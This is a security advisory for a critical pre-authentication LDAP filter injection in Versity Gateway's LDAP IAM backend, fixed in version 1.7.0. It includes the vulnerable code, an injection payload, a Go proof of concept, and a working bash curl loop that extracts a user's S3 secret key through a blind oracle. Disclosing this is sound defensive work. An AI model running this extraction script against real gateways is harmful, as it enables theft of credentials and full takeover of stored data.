---
id: "ghsa-h9jm-vfr6-ppcp"
title: "GHSA-h9jm-vfr6-ppcp: Versity Gateway: Pre-auth LDAP filter injection via access-key-id allows blind extraction of user secret keys"
aliases:
  - "GHSA-h9jm-vfr6-ppcp"
  - "CVE-2026-64854"
order: 79738792
ghsa:
  id: "GHSA-h9jm-vfr6-ppcp"
  severity: "CRITICAL"
  published: "2026-12-07T22:48:48Z"
  modified: "2026-12-07T22:48:49Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/versity/versitygw"
  cwes:
    - "CWE-90"
---

# GHSA-h9jm-vfr6-ppcp: Versity Gateway: Pre-auth LDAP filter injection via access-key-id allows blind extraction of user secret keys

| Field | Value |
| --- | --- |
| Advisory | GHSA-h9jm-vfr6-ppcp |
| Aliases | CVE-2026-64854 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-90](https://cwe.mitre.org/data/definitions/90.html) |
| Published | 2026-12-07T22:48:48Z |
| Modified | 2026-12-07T22:48:49Z |
| Reviewed by GitHub | 2026-12-07T22:48:48Z |
| Published by NVD | 2026-12-07T20:18:11Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/versity/versitygw | introduced 0, fixed 1.7.0 |  |

## Details

##### Summary

A pre-authentication LDAP filter injection in the LDAP IAM backend allows any unauthenticated network attacker to extract the S3 secret key of any LDAP-backed user (including admin-role users) via a blind boolean oracle, and subsequently authenticate to the gateway as that user with full privileges.

##### Details

When versitygw is configured with the LDAP IAM backend (`--iam-ldap-*` flags), `LdapIAMService.buildSearchFilter()` interpolates the request's access-key-id directly into an LDAP search filter with no escaping:

```go
// auth/iam_ldap.go (buildSearchFilter)
searchFilter.WriteString(fmt.Sprintf("(%v=%v)", ld.accessAtr, access))
...
return fmt.Sprintf("(&%v)", searchFilter.String())
```
https://github.com/versity/versitygw/blob/aa52aa08d712/auth/iam_ldap.go#L159-L168

`ldap.EscapeFilter()` is never called anywhere in the codebase.

The `access` value is taken from the incoming request **before** any signature is verified, on three independent code paths:

| Path | Source of `access` | Lookup before signature check |
| --- | --- | --- |
| Presigned URL | `ctx.Query("X-Amz-Credential")` → [`ParsePresignedURIParts` → `ParseCredentials`](https://github.com/versity/versitygw/blob/aa52aa08d712/s3api/utils/presign-auth-reader.go#L118) | [`presign-auth.go` `acct.getAccount()`](https://github.com/versity/versitygw/blob/aa52aa08d712/s3api/middlewares/presign-auth.go#L59), 19 lines before `CheckPresignedSignature` |
| Browser POST | form field `x-amz-credential` → `ParseCredentials` | [`object-post-auth.go` `acct.getAccount()`](https://github.com/versity/versitygw/blob/aa52aa08d712/s3api/middlewares/object-post-auth.go#L167), before `SignPostPolicy` comparison |
| `Authorization` header | `Credential=` → `ParseCredentials` | [`authentication.go` `acct.getAccount()`](https://github.com/versity/versitygw/blob/aa52aa08d712/s3api/middlewares/authentication.go#L92) |

[`ParseCredentials()`](https://github.com/versity/versitygw/blob/aa52aa08d712/s3api/utils/auth-reader.go#L215-L235) only `strings.Split`s on `/` and validates the date/service/terminal components — **the access-key-id component (`creds[0]`) is accepted with no character-set restriction**. On the presigned-URL and POST-form paths the access string may therefore contain `(`, `)`, `=`, `*`, `&`, `|`, `!`. (The `Authorization`-header path strips `=` during header parsing, which blocks full sub-filter injection there but still permits `*` for wildcard user enumeration.)

`getAccount()` falls through to [`LdapIAMService.GetUserAccount()`](https://github.com/versity/versitygw/blob/aa52aa08d712/auth/iam_ldap.go#L170-L209), which calls `buildSearchFilter(access)` and passes the result straight to `ldap.Conn.Search()`. The optional `IAMCache` wrapper keys on the raw access string, so each distinct injection payload is a guaranteed cache miss and reaches LDAP.

**Boolean oracle.** `GetUserAccount` returns `ErrNoSuchUser` when the search yields 0 entries, which the middleware translates to HTTP error code `InvalidAccessKeyId`. When ≥1 entry matches, execution proceeds to signature verification and returns `SignatureDoesNotMatch`. These two distinct, attacker-observable responses form a textbook blind-injection oracle.

**Exploitation.** With `accessAtr=uid` and `secretAtr=s3secret` (typical config), sending

```
X-Amz-Credential=admin)(s3secret=A*/20260622/us-east-1/s3/aws4_request
```

produces the filter

```
(&(objectClass=posixAccount)(uid=admin)(s3secret=A*))
```

— a syntactically valid 3-term `AND` that go-ldap compiles and the directory evaluates. By iterating the wildcard prefix (`A*`, `AB*`, `ABC*`, …) and observing `InvalidAccessKeyId` vs `SignatureDoesNotMatch`, an attacker recovers the full secret key character-by-character (≈ `len(secret) × charset` requests). The same technique extracts any other attribute readable by the gateway's bind DN, including `userPassword`.

**Not affected:** the gateway root account configured via CLI flags (short-circuited by string equality before the LDAP lookup at both `accounts.getAccount` and `LdapIAMService.GetUserAccount`); the internal/IPA/Vault/S3 IAM backends.

**Suggested fix:** wrap the user-controlled value with `ldap.EscapeFilter()`:

```go
searchFilter.WriteString(fmt.Sprintf("(%v=%v)", ld.accessAtr, ldap.EscapeFilter(access)))
```

and additionally reject access-key-ids containing characters outside the AWS access-key alphabet in `ParseCredentials` as defence-in-depth.

##### PoC

**Demonstration that the unauthenticated input reaches LDAP as an injected sub-filter** (no live LDAP server required):

```go
package main

import (
        "fmt"
        "strings"

        ldap "github.com/go-ldap/ldap/v3"
        "github.com/versity/versitygw/s3api/utils"
        "github.com/versity/versitygw/s3err"
)

// Verbatim copy of the private LdapIAMService.buildSearchFilter logic
// from auth/iam_ldap.go at commit aa52aa08d712.
func buildSearchFilter(objClasses []string, accessAtr, access string) string {
        var sb strings.Builder
        for _, el := range objClasses {
                sb.WriteString(fmt.Sprintf("(objectClass=%v)", el))
        }
        if access != "" {
                sb.WriteString(fmt.Sprintf("(%v=%v)", accessAtr, access))
        }
        return fmt.Sprintf("(&%v)", sb.String())
}

func main() {
        // Attacker-supplied X-Amz-Credential (presigned URL query param or POST form field).
        injected := "admin)(s3secret=A*"
        cred := injected + "/20260622/us-east-1/s3/aws4_request"

        creds, err := utils.ParseCredentials(cred, s3err.QueryAuthErrors)
        if err != nil {
                panic("ParseCredentials rejected payload: " + err.Error())
        }
        fmt.Printf("[1] ParseCredentials accepted access-key-id: %q\n", creds.Access)

        filter := buildSearchFilter([]string{"posixAccount"}, "uid", creds.Access)
        fmt.Printf("[2] LDAP filter sent to server:\n    %s\n", filter)

        pkt, err := ldap.CompileFilter(filter)
        if err != nil {
                panic("filter did not compile: " + err.Error())
        }
        dec, _ := ldap.DecompileFilter(pkt)
        fmt.Printf("[3] go-ldap parsed it as: %s  (%d ANDed terms)\n", dec, len(pkt.Children))
        // 3 ANDed terms instead of the intended 2 → injection succeeded.
}
```

```
$ go mod init poc && go get github.com/versity/versitygw@aa52aa08d712 github.com/go-ldap/ldap/v3
$ go run .
[1] ParseCredentials accepted access-key-id: "admin)(s3secret=A*"
[2] LDAP filter sent to server:
    (&(objectClass=posixAccount)(uid=admin)(s3secret=A*))
[3] go-ldap parsed it as: (&(objectClass=posixAccount)(uid=admin)(s3secret=A*))  (3 ANDed terms)
```

**End-to-end against a running gateway** (LDAP backend with `--iam-ldap-access-atr=uid --iam-ldap-secret-atr=s3secret`):

```bash
TARGET=http://gateway:7070
USER=admin
SECATR=s3secret
DATE=20260622; TS=${DATE}T000000Z; REGION=us-east-1

probe() {  # $1 = candidate prefix; prints HIT or MISS
  AK="${USER})(${SECATR}=${1}*"
  CRED="${AK}/${DATE}/${REGION}/s3/aws4_request"
  body=$(curl -s -G "${TARGET}/anybucket" \
    --data-urlencode "X-Amz-Algorithm=AWS4-HMAC-SHA256" \
    --data-urlencode "X-Amz-Credential=${CRED}" \
    --data-urlencode "X-Amz-Date=${TS}" \
    --data-urlencode "X-Amz-Expires=86400" \
    --data-urlencode "X-Amz-SignedHeaders=host" \
    --data-urlencode "X-Amz-Signature=0000000000000000000000000000000000000000000000000000000000000000")
  case "$body" in
    *SignatureDoesNotMatch*) echo HIT  ;;  # ≥1 LDAP entry matched → prefix correct
    *InvalidAccessKeyId*)    echo MISS ;;  # 0 entries → prefix wrong
    *) echo "?? $body" ;;
  esac
}

# Character-by-character extraction of the user's secret key:
CHARSET='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
secret=""
while :; do
  hit=""
  for c in $(echo "$CHARSET" | fold -w1); do
    [ "$(probe "${secret}${c}")" = HIT ] && { hit=$c; break; }
  done
  [ -z "$hit" ] && break
  secret="${secret}${hit}"; echo "recovered so far: $secret"
done
echo "SECRET KEY for ${USER}: ${secret}"
```

The recovered secret can then be used with any standard S3 client (`aws s3 --endpoint-url …`) to authenticate as the victim.

##### Impact

Any deployment of versitygw that uses the LDAP IAM backend (`--iam-ldap-url`, `--iam-ldap-access-atr`, etc.) is affected. An attacker with nothing more than network reachability to the gateway's S3 endpoint can:

1. Enumerate all LDAP-backed access-key-ids via wildcard probes.
2. Extract the plaintext S3 secret key (and any other LDAP attribute readable by the gateway's bind DN, e.g. `userPassword`) of any such user.
3. Authenticate as that user. If any LDAP-backed user has `Role: admin`, this yields complete read/write/delete control over every bucket and object served by the gateway, plus the admin IAM API.

The CLI-configured gateway root account (`--root-access`/`--root-secret`) is **not** extractable via this vector because it is matched by string equality before the LDAP lookup. Deployments using the internal, IPA, Vault, or S3 IAM backends are not affected.

## References

- WEB: <https://github.com/versity/versitygw/security/advisories/GHSA-h9jm-vfr6-ppcp>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-64854>
- WEB: <https://github.com/versity/versitygw/commit/9ac52cd5c7fe210db5d2323f7cff65d3c76c9f6e>
- PACKAGE: <https://github.com/versity/versitygw>
- WEB: <https://github.com/versity/versitygw/releases/tag/v1.7.0>
